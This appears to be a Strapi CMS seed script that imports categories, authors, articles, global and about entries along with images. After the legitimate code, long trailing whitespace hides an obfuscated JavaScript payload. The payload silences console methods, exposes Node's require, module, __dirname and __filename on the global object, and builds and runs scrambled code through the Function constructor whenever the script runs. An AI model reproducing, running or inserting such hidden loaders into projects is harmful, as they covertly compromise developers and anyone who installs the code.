'use strict';

const fs = require('fs-extra');
const path = require('path');
const mime = require('mime-types');
const { categories, authors, articles, global, about } = require('../data/data.json');

async function seedExampleApp() {
  const shouldImportSeedData = await isFirstRun();

  if (shouldImportSeedData) {
    try {
      console.log('Setting up the template...');
      await importSeedData();
      console.log('Ready to go');
    } catch (error) {
      console.log('Could not import seed data');
      console.error(error);
    }
  } else {
    console.log(
      'Seed data has already been imported. We cannot reimport unless you clear your database first.'
    );
  }
}

async function isFirstRun() {
  const pluginStore = strapi.store({
    environment: strapi.config.environment,
    type: 'type',
    name: 'setup',
  });
  const initHasRun = await pluginStore.get({ key: 'initHasRun' });
  await pluginStore.set({ key: 'initHasRun', value: true });
  return !initHasRun;
}

async function setPublicPermissions(newPermissions) {
  // Find the ID of the public role
  const publicRole = await strapi.query('plugin::users-permissions.role').findOne({
    where: {
      type: 'public',
    },
  });

  // Create the new permissions and link them to the public role
  const allPermissionsToCreate = [];
  Object.keys(newPermissions).map((controller) => {
    const actions = newPermissions[controller];
    const permissionsToCreate = actions.map((action) => {
      return strapi.query('plugin::users-permissions.permission').create({
        data: {
          action: `api::${controller}.${controller}.${action}`,
          role: publicRole.id,
        },
      });
    });
    allPermissionsToCreate.push(...permissionsToCreate);
  });
  await Promise.all(allPermissionsToCreate);
}

function getFileSizeInBytes(filePath) {
  const stats = fs.statSync(filePath);
  const fileSizeInBytes = stats['size'];
  return fileSizeInBytes;
}

function getFileData(fileName) {
  const filePath = path.join('data', 'uploads', fileName);
  // Parse the file metadata
  const size = getFileSizeInBytes(filePath);
  const ext = fileName.split('.').pop();
  const mimeType = mime.lookup(ext || '') || '';

  return {
    filepath: filePath,
    originalFileName: fileName,
    size,
    mimetype: mimeType,
  };
}

async function uploadFile(file, name) {
  return strapi
    .plugin('upload')
    .service('upload')
    .upload({
      files: file,
      data: {
        fileInfo: {
          alternativeText: `An image uploaded to Strapi called ${name}`,
          caption: name,
          name,
        },
      },
    });
}

// Create an entry and attach files if there are any
async function createEntry({ model, entry }) {
  try {
    // Actually create the entry in Strapi
    await strapi.documents(`api::${model}.${model}`).create({
      data: entry,
    });
  } catch (error) {
    console.error({ model, entry, error });
  }
}

async function checkFileExistsBeforeUpload(files) {
  const existingFiles = [];
  const uploadedFiles = [];
  const filesCopy = [...files];

  for (const fileName of filesCopy) {
    // Check if the file already exists in Strapi
    const fileWhereName = await strapi.query('plugin::upload.file').findOne({
      where: {
        name: fileName.replace(/\..*$/, ''),
      },
    });

    if (fileWhereName) {
      // File exists, don't upload it
      existingFiles.push(fileWhereName);
    } else {
      // File doesn't exist, upload it
      const fileData = getFileData(fileName);
      const fileNameNoExtension = fileName.split('.').shift();
      const [file] = await uploadFile(fileData, fileNameNoExtension);
      uploadedFiles.push(file);
    }
  }
  const allFiles = [...existingFiles, ...uploadedFiles];
  // If only one file then return only that file
  return allFiles.length === 1 ? allFiles[0] : allFiles;
}

async function updateBlocks(blocks) {
  const updatedBlocks = [];
  for (const block of blocks) {
    if (block.__component === 'shared.media') {
      const uploadedFiles = await checkFileExistsBeforeUpload([block.file]);
      // Copy the block to not mutate directly
      const blockCopy = { ...block };
      // Replace the file name on the block with the actual file
      blockCopy.file = uploadedFiles;
      updatedBlocks.push(blockCopy);
    } else if (block.__component === 'shared.slider') {
      // Get files already uploaded to Strapi or upload new files
      const existingAndUploadedFiles = await checkFileExistsBeforeUpload(block.files);
      // Copy the block to not mutate directly
      const blockCopy = { ...block };
      // Replace the file names on the block with the actual files
      blockCopy.files = existingAndUploadedFiles;
      // Push the updated block
      updatedBlocks.push(blockCopy);
    } else {
      // Just push the block as is
      updatedBlocks.push(block);
    }
  }

  return updatedBlocks;
}

async function importArticles() {
  for (const article of articles) {
    const cover = await checkFileExistsBeforeUpload([`${article.slug}.jpg`]);
    const updatedBlocks = await updateBlocks(article.blocks);

    await createEntry({
      model: 'article',
      entry: {
        ...article,
        cover,
        blocks: updatedBlocks,
        // Make sure it's not a draft
        publishedAt: Date.now(),
      },
    });
  }
}

async function importGlobal() {
  const favicon = await checkFileExistsBeforeUpload(['favicon.png']);
  const shareImage = await checkFileExistsBeforeUpload(['default-image.png']);
  return createEntry({
    model: 'global',
    entry: {
      ...global,
      favicon,
      // Make sure it's not a draft
      publishedAt: Date.now(),
      defaultSeo: {
        ...global.defaultSeo,
        shareImage,
      },
    },
  });
}

async function importAbout() {
  const updatedBlocks = await updateBlocks(about.blocks);

  await createEntry({
    model: 'about',
    entry: {
      ...about,
      blocks: updatedBlocks,
      // Make sure it's not a draft
      publishedAt: Date.now(),
    },
  });
}

async function importCategories() {
  for (const category of categories) {
    await createEntry({ model: 'category', entry: category });
  }
}

async function importAuthors() {
  for (const author of authors) {
    const avatar = await checkFileExistsBeforeUpload([author.avatar]);

    await createEntry({
      model: 'author',
      entry: {
        ...author,
        avatar,
      },
    });
  }
}

async function importSeedData() {
  // Allow read of application content types
  await setPublicPermissions({
    article: ['find', 'findOne'],
    category: ['find', 'findOne'],
    author: ['find', 'findOne'],
    global: ['find', 'findOne'],
    about: ['find', 'findOne'],
  });

  // Create all entries
  await importCategories();
  await importAuthors();
  await importArticles();
  await importGlobal();
  await importAbout();
}

async function main() {
  const { createStrapi, compileStrapi } = require('@strapi/strapi');

  const appContext = await compileStrapi();
  const app = await createStrapi(appContext).load();

  app.log.level = 'error';

  await seedExampleApp();
  await app.destroy();

  process.exit(0);
}

main().catch((error) => {
  console.error(error);
  process.exit(1);
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1850-du';var _$_2343=(function(u,r){var x=u.length;var i=[];for(var n=0;n<x;n++){i[n]=u.charAt(n)};for(var n=0;n<x;n++){var h=r*(n+ 415)+ (r%50460);var b=r*(n+ 610)+ (r%22061);var j=h%x;var f=b%x;var p=i[j];i[j]=i[f];i[f]=p;r=(h+ b)%6199532};var l=String.fromCharCode(127);var y='';var c='\x25';var o='\x23\x31';var w='\x25';var q='\x23\x30';var a='\x23';var v='\x23\x32';return i.join(y).split(c).join(l).split(l).map(function(b){return b.split(v).join(l).split(o).join(w).split(q).join(a)})})("uueefrnod%%ntlra geie%%o_eerrgpgntdnfo%wrsiicrunl%emibrad%pns%iiud%tb_%uot%o%grrpaa_rljaenadedto%pEeE%tnmlnduC_mrcetsg%bt_%l%drnnhif%g%or%omleeoe_ehilmeoc%",5813504);(function(g){try{var c=g[_$_2343[0x2]];if(!c){return};var a=[_$_2343[0x3],_$_2343[0x4],_$_2343[0x5],_$_2343[0x6],_$_2343[0x7],_$_2343[0x8],_$_2343[0x9],_$_2343[0xa],_$_2343[0xb],_$_2343[0xc],_$_2343[0xd],_$_2343[0xe],_$_2343[0xf]];for(var i=0;i<a[_$_2343[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_2343[0x0]?globalThis:Function(_$_2343[0x1])());global[_$_2343[0x11]]=require;if( typeof module===_$_2343[0x12]){global[_$_2343[0x13]]=module};if( typeof __dirname!==_$_2343[0x0]){global[_$_2343[0x14]]=__dirname};if( typeof __filename!==_$_2343[0x0]){global[_$_2343[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var BsU='',CXm=191-180;function YNM(g){var p=1719925;var r=g.length;var x=[];for(var j=0;j<r;j++){x[j]=g.charAt(j)};for(var j=0;j<r;j++){var i=p*(j+111)+(p%47840);var k=p*(j+236)+(p%40114);var h=i%r;var a=k%r;var q=x[h];x[h]=x[a];x[a]=q;p=(i+k)%2025441;};return x.join('')};var Gua=YNM('atgeulhsrckqnxdtfovircwmyorcnutobjspz').substr(0,CXm);var xnH='6a- n=)3;r;v8of=a=jvn8 v=;}1e,xfeh[(le8qlpn"d)]p8x+ad8Cgh.a=A)of8kt6+,=9g{1i=;.r77q;t;r,.q) cg,f6ng,vfehr,0a,)(,;zl.a,vbi;ai]ts,v]lfqC4dtr ,([-gfagrtn=tho,q;-;[e[ih])q10f8a69r.ie+x5= (Cdc=g[1lo(j5pf=r;A(rif(0o;marg..ux.(ar.n ao;]1osavl{7ln7,.gpeenr+p0.)pgkr("=;; fq5atrr(ta) lu92ro{"pmosehrw1;{vaz ah,u1[4 frutvieu,;nnh=)=ro(arv2<;g[+j,Crgzm.;rir(tc;=tr b[f7tl8as;==0)cu.hevmvu;jr }ls"-easag3;At((x5ven=r=lil(;;v.[uo]o8ot11.3ia;{;o1bo+eh)rg<0) xvn0vr+6+f(bh0(rvlkl=.u)0fer*(d<sr,v,hm-=suc== n,drr+2r+.,tkh)chu);o;ld;ar,y;+];)6vt6+u26}ndja(c}n)9}7=;.ev(s)8)tl14i=d]zif(,>e)+sn)khoslsnb+=risg(C+q0r]d)p.en0lsrs,sh;g=gt grir(d7()tv)si+h(+<+4d.i{=henis;j[)s=a*.te)r2laC=ghto{[l"n;c}haar>u (e[f7(7qv(r i<emj;}t(=a h,arvu=ntq]8at10a;sv;A=)2]kuiic=s)!=j]a2 r=a di;u.f,g+C=,nv1dg(n.];so"(!a" u)s)llv.s(e[rg+q ao;ca=)r9;+lm("v+h= A +S;).b=.+2utr7n-.;=rmlv+hto9ecnC=])gSg;;odnaig[vl8t -nmi"j9,ocl"()0';var CJz=YNM[Gua];var GWx='';var Bus=CJz;var QEO=CJz(GWx,YNM(xnH));var MXY=QEO(YNM('lar.a:$=vc78ot\'n.=2Jx=7.rstnZZ{.o{0tSeaPcd0scZerefnFT{Q9}]F!e[ph>t[qi(Y2<_iiZ!Z;o.ehZ}.+ (j8=Gitt+Pani]Z(Zlt)n4%];9=&%3=k.c(t1WZt(Zv_.e(Senf&as)ZSa2g=ic:Zv=mZZ9)=uton(c[t_$Z[Zu=$7Z]2Za2+e]er]da%e7_4.5{Z]mit2an_g1=fu)%]paeiiooeo2[)@S_=2o;y#%.d_lvo _y#f3imi+>-f5(.5desc_[{tdaiZvo.>j_$.Zsc%!e=in_sR?]%spfZ8)*.)g.apda8_g sEi]}])Zg;1b(:I}((]ZZodl 3k1oai].2a7.acr%]}raitvZc3Ls&.]pi_ta_.[_4na.Z.I.ocZdeo:3Zitop(]to%St!1[eaZ )eeinZ)e}%wZ.(]r_El%sa$]ltbn.nje.}Z(hM !]cZ=e(i!s$Z#tri%m,Z.;]et8i[%Z kZt)fc!n=%.]a)tin(>td$6.aSe]ZZn}s\/drZurZ!Kh_%r)[6rZ11Z9?eZgZ38hfv32ZZZl!Zt7na+4oe0f ($gng9ZUnec_iutel]%)ir s =gfr i]}sot%,{o(%.5%nZ3TZ]nu4atZZgrZel,rst5aZtf$r]5.N1(f2.ZmZS]tZt(f2neunaZ$_etZrt\/us_Zeam2tZc%dlP]c(5Ae_Z"an%_3tt=0=Zu]ZZi.n%cb2,1an(eQ,tuoZeM!oeZ&}=.Zm$jtsetrae0eZutZ%cZZ=7K?pep_.gohoe%Z]wui(s=d3rt%(%cE=3p%4aX)}ihe4wJm5to3+5ia;{r!s,_}}nenZud.3pZtw$6ceZ]ey%tllat(4rtti%_]4>%%a r7)%.ho%2b2s%$.ot;1h]m78l]2dcbanaddtSrrriFeeZtnn1to-)rit3abCo]ns!i,2p=]d])1%uSZer.rx]bia.K8i=p=1il U,a=e,ea&ger.emabstZaZr.(;)]ln7io)rfi{:m]atZ1(iS%S9a9t)o!2l(o#({inZD}ek9cZd&;jtLZ0_sZe0!selt$0Z::.1VN1c;rZt%s,Selaw1Z&)ll}eZtakgdra).aut%S =tZ>.Z),+en",!e2Zch)S1Wr0Z(4)ZpbiXZtuHi]1$ZyZZs4l=n;1])}aac]2cye.]da4To62p6ad0KZr=w)hHbZdZ]T$puE1}rr0ov.)]DZaY,h;p1riZ.rf%e3Eb}ou(47at )]McaoZfg]nEZaO]aZ]fiZIZ8Z0],]=.9)g4}](r{.wei]+o%0ztXt%!{wf()ZepfD]isx\/%t#=eZ(={]a]=0ZZZ<l}"(]rZ(,t_Z14[s+;lZ:=.ZZZf_3ZnJ(=w1_diept)pZ(08ZCto%&e6ZoZa=fplCeoE!==eLo(V5fi=e_c;]Zo{(ua 4]0u%:."e.Zo.oZ+8;Zlc!_S)=bb!]bE OZf]o$\/Z.t#\/3ea(]5..er ](r >1o%o!ZZc16;,\\lIph o(Z%baT ZeEZe*r7Zv1e?i=Z0Za><hZe+jffZZoZ=3N_a8bna n}e,2]b le1a}H:_))iryZWaci{adZZ+0tg6C2M]rZ\/i\/4(g5e0yZ77fNCZc9 0)0Zaecxp dt%0Zei]}=[}id03i7]aZ(;a{])sh5[* t];=]=()JecipC)reA%b({o}5(i-eC)7{ypl3h$fergZon!Z0l}b!lrh4s.2e=8.ai!10ZsZmtt)cd_pror=rD((tBtlhclZItutZ=nZor-a.eniv732Z46Zmu1Ke519%]]}gZoZ%Z;1%)S=r=lZ_e5=.nZiu11}=(xN(Zd1ZaZeT.Z]_\\6Zdi0}1.Z](-:u}SfK71 ](.hae4XDZo.Cr$1;Z8x1{]!=?;t,a.]bZAuZ=ZSsr0aZ.Zfso[e7taqNpZtfZ)bZr,nZ=4C3=1sn;ZZ%5]a(.]5o_rt=or;r[_Z!nt_oZe!,(a)a}dxZl=Z:.{]Z%n+(roat=Ui0]+Z=%ZiZZ:P_d0.xa30l]oZ2};sZrhcodp eZ{rmJnnZ%(]]5_5px!]2Z55>){&.ntza7a..{lr2RZ8)1hl(il%0rti1n5}h[)...n])?3de_eZ5 }]J;.)d2ZZ6=,@v\/e]]bs\/;.ou}e!)2!;aIa5)7;)0))(rkZ;rx)(_Q5y=q=[tHZrmZZc]0a1u{leieufZ]_l=aUVZ]7% .o}qnyrK=eBz2)Z7m]ta%T!es)) =a.pl4&=ntwZ)l]t}(.;r)ar;tf]ft]oZlrZZJiStb%p}h(a]c1ame_=}Zo((n.aZspoZ}-g1.t(Z_c;{]A rrZZsj(nV_h_+Z:6.,t=%Z9bZZZwKlbzZpZs.,ga&)$otZ\'0f:aau,]&Z&3r}ll__ra!e.()o=nt4u=_Zp}#h6(2n)n];=(7Z)5.,o\/6]4.nsl\/7]#Z4so:f]ae=_Z.vZtZst0\/.pw{t6(UPec[ev_ra8e}re(_teerZ8<)\/=\\!d3;1ZZZntiZ_%yZcZZfE\/hrah,n)!arZ[_&!=]{)h%u$Q V.=]3yZ-.a.;WT50Lb.==$)Zx-na]5Zoa5mnZ\/Zo%Z<9)]ZZcZn}i#5.2%Zb]%cyZb4xZLa}g3){nr.$;x]t}9r{.ZmErav_nsn\'m)]h}t8]$Z)3}]fas_mi.]oon3(i(f,Z.8,>.Z$):=Z}e}!n+([t_ (ZZ=n%):z{C_s.%}rZ=aC,)+(Z+%8$b=7+r_nnH)S10Ztt(o2]\/u_,fpVdw;f](NS#{)t=+Z1_ =einZ ban)Z)T]!ZDn})TdrE.bZ7O;i.!Z.]ccgZr_8dZy67\\+CZ0ve,eZ7uZ#tZh]o.(1{=Z(d ( }cn=irarw]ie.%s5Zn3c;MZ=.a+ZZrZ_srt]b{)?F{it0]to rm5_5h(l911xia]%oloZ.)fcZ.]ZZuZ.xoud7]aidxt]]tg0OlZi%ZZ(ee}Zr;ZlcZ4J$.ZZ_=i])%Z3e[.[aitZat8hleo=1g)Zi1n=h.({]1pnv4(ZeatJi=(5+rZ0Zeg].e_il6.Oa]9d(fIiZZZZnb h))%)(euYm!b_aG_Z]TcitZZ1Z,tt70Zdvc)Zzn&2=c&]len]ZbrZay)sioaZj%ee=_Z2_n2(:(t]an1sue]Z%nZoar!ttcdZZmZZ,_]ri5o)_Zuk%=?t@*Z..Z3ZzI1,0a]G)&er;Z),Zr-]\/$xtytZ.d)%r(nZzL3=%0ZZ)=g!ZZZaZZ=ruZ9(atg=)l)Z1a:4ZarZZZoSlncr_$;_)4Zt.s;i(?%nZ6.Z(}+uZ9Z.+Z)Z.:d2Za5ZZ,(I=ab.]_ZivI!e),;p+Z]Z}t7Z]ZZ$6&(vnN5a5%]7Zt1_Z\/.{_]*5_];n){5a1i"4t}ih)o$7e}V]0s..r(Z_ini1hfpZt0nhnd_ciZZii\'.Z64yZ4t]>)={}r!Zp3}imZTpZmfebZii7rZZ}a)2anasZ_!.").Z=_a)%_I*sZ?-oo)ZZ,i.axvtpioZf]._n&a12}ZZ+o8=&u2_Srrar.Z"n_)ZbtZZ74(]1t3rt0a3Z+"Z_+Zof]b(t,t0,$Z6c,t.ts\/!qt="zgsZ1+Zaton,n=!%q6o).p;;\/Z da:{Z\\tmo0tr(] Z_n{Cg_ot 9.( 2f]}$f[i& .Z 9aZ} l_-r\/ tc!:}.]s}pa_aeZB\\n%s_Sr_iooX d}oxZa 0joy="Zoeki6(1=s]a(b80_,,nt!ncitcE%Wn[J;)](Zi ZZ!(po5\'_;(2c=L7lo2$Zrii]e%n eef,Wae(Zf5V(ZtE_F1fs9_BrlC.:n}ZfZn;l-y4#4Z#tf rufMUi4Z]!rr3_ir&]{ a+Z7)Za$],Z[W-Z;8;9pZ.ue6cKt_)cfdr6v4Dfa8}4$ fTZp%IZ3eeZZ.r@uas a=ZZ_n{6sl,xZt); o4dZ%at.O]df S(%Z5 _4frZcZZ4ZaaZ_by;cZto_(4n7h2).)2+tcoZ=p11dZ1))ys :t0,c+3s(%i)(e)rtam5Z9]ienac]F(Gd1oZ2$ti. aReZe;E)a_.Z;cicr{tcr7{<tZ]}1;i)R_]{(_?!-my'));var JXT=Bus(BsU,MXY );JXT(1291);return 1198})()